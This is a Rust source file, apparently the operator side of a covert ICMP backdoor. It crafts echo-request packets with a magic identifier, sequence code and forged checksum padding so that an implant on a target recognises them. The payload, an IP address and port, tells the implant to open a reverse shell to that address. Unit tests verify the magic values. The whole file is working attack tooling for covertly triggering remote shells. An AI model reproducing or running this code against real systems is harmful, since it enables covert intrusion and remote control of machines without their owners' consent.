use std::net::Ipv4Addr;
use std::time::Duration;

use icmp_socket::{Icmpv4Message, RawSocket4};

pub const TRIGGER_ICMP_MAGIC: u32 = 0x1929_1955;
pub const TRIGGER_ICMP_CHECKSUM: u16 = (TRIGGER_ICMP_MAGIC >> 16) as u16;
pub const TRIGGER_ICMP_ID: u16 = TRIGGER_ICMP_MAGIC as u16;
pub const SEQ_MAGIC: u16 = 0x1400;
pub const DEFAULT_PORT: u16 = 8081;

#[repr(u8)]
#[derive(Copy, Clone, Debug, PartialEq, Eq)]
pub enum ActionKind {
    RevShell = 0x01,
}

impl ActionKind {
    pub const fn from_code(code: u8) -> Option<Self> {
        match code {
            0x01 => Some(Self::RevShell),
            _ => None,
        }
    }

    pub const fn code(self) -> u8 {
        self as u8
    }

    pub const fn from_seq(seq: u16) -> Option<Self> {
        if (seq & 0xff00) != SEQ_MAGIC {
            return None;
        }
        Self::from_code((seq & 0xff) as u8)
    }
}

pub fn sum_words(data: &[u8]) -> u64 {
    let mut sum = 0u64;
    let mut i = 0;
    while i + 1 < data.len() {
        sum += ((data[i] as u64) << 8) | (data[i + 1] as u64);
        i += 2;
    }
    if i < data.len() {
        sum += (data[i] as u64) << 8;
    }
    sum
}

pub fn fold(mut sum: u64) -> u16 {
    while sum >> 16 != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    sum as u16
}

pub fn icmp_checksum(msg: &[u8]) -> u16 {
    !fold(sum_words(msg))
}

pub fn patch_word(sum: u64, target: u16) -> u16 {
    let modulus = 0xffffu64;
    let s = fold(sum) as u64;
    let desired = u64::from(!target);
    ((desired + modulus - (s % modulus)) % modulus) as u16
}

fn header(seq: u16) -> [u8; 8] {
    let mut h = [8, 0, 0, 0, 0, 0, 0, 0];
    h[4..6].copy_from_slice(&TRIGGER_ICMP_ID.to_be_bytes());
    h[6..8].copy_from_slice(&seq.to_be_bytes());
    h
}

pub fn checksum_pad(seq: u16, payload: &[u8]) -> [u8; 2] {
    let h = header(seq);
    let mut msg = Vec::with_capacity(8 + payload.len());
    msg.extend_from_slice(&h);
    msg.extend_from_slice(payload);
    let w = patch_word(sum_words(&msg), TRIGGER_ICMP_CHECKSUM);
    if msg.len() % 2 == 0 {
        w.to_be_bytes()
    } else {
        w.to_le_bytes()
    }
}

pub fn wire_message(seq: u16, payload: &[u8]) -> Vec<u8> {
    let pad = checksum_pad(seq, payload);
    let mut data = payload.to_vec();
    data.extend_from_slice(&pad);
    let h = header(seq);
    let mut msg = Vec::with_capacity(8 + data.len());
    msg.extend_from_slice(&h);
    msg.extend_from_slice(&data);
    let c = icmp_checksum(&msg);
    msg[2..4].copy_from_slice(&c.to_be_bytes());
    msg
}

pub fn revshell_payload(ip: Ipv4Addr, port: u16) -> Vec<u8> {
    let mut data = ip.octets().to_vec();
    data.extend_from_slice(&port.to_be_bytes());
    data
}

pub fn send_trigger(dst: Ipv4Addr, action: ActionKind, payload: &[u8]) -> std::io::Result<()> {
    let seq = SEQ_MAGIC | action.code() as u16;
    let pad = checksum_pad(seq, payload);
    let mut data = payload.to_vec();
    data.extend_from_slice(&pad);

    let msg = Icmpv4Message::echo_request(TRIGGER_ICMP_ID, seq, data);
    let mut socket = RawSocket4::open()?;
    socket.set_read_timeout(Some(Duration::from_millis(500)))?;
    socket.send_to(dst, &msg)?;

    if let Ok((Icmpv4Message::EchoReply { identifier, sequence, .. }, from)) = socket.recv_from() {
        if identifier == TRIGGER_ICMP_ID && sequence == seq {
            println!("reply from {} id={:#x} seq={:#x}", from, identifier, sequence);
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn magic(msg: &[u8]) -> u32 {
        u32::from_be_bytes([msg[2], msg[3], msg[4], msg[5]])
    }

    #[test]
    fn magic_and_pad_hit_target() {
        for seq in [0x1401u16, 0x1405, 0x14ff] {
            for payload in [&b""[..], b"a", b"ab", b"ab\x00\x00", b"hello-action", b"\xff\xff\xff"] {
                let msg = wire_message(seq, payload);
                assert_eq!(magic(&msg), TRIGGER_ICMP_MAGIC);
                assert_eq!(&msg[6..8], &seq.to_be_bytes());
                let mut zero = msg.clone();
                zero[2] = 0;
                zero[3] = 0;
                assert_eq!(icmp_checksum(&zero), TRIGGER_ICMP_CHECKSUM);
                assert_eq!(msg.len(), 8 + payload.len() + 2);
            }
        }
    }

    #[test]
    fn known_echo_checksum() {
        let mut msg = vec![8, 0, 0, 0, 0, 1, 0, 1];
        let c = icmp_checksum(&msg);
        msg[2..4].copy_from_slice(&c.to_be_bytes());
        assert_eq!(c, 0xf7fd);
        assert_eq!(icmp_checksum(&msg), 0);
    }

    #[test]
    fn action_codes_roundtrip() {
        assert_eq!(ActionKind::from_code(0x01), Some(ActionKind::RevShell));
        assert_eq!(ActionKind::RevShell.code(), 0x01);
        assert_eq!(ActionKind::from_seq(0x1401), Some(ActionKind::RevShell));
        for code in [0x02, 0x03, 0x04, 0x05, 0x06] {
            assert_eq!(ActionKind::from_code(code), None);
        }
        assert_eq!(ActionKind::from_seq(0x1501), None);
    }
}
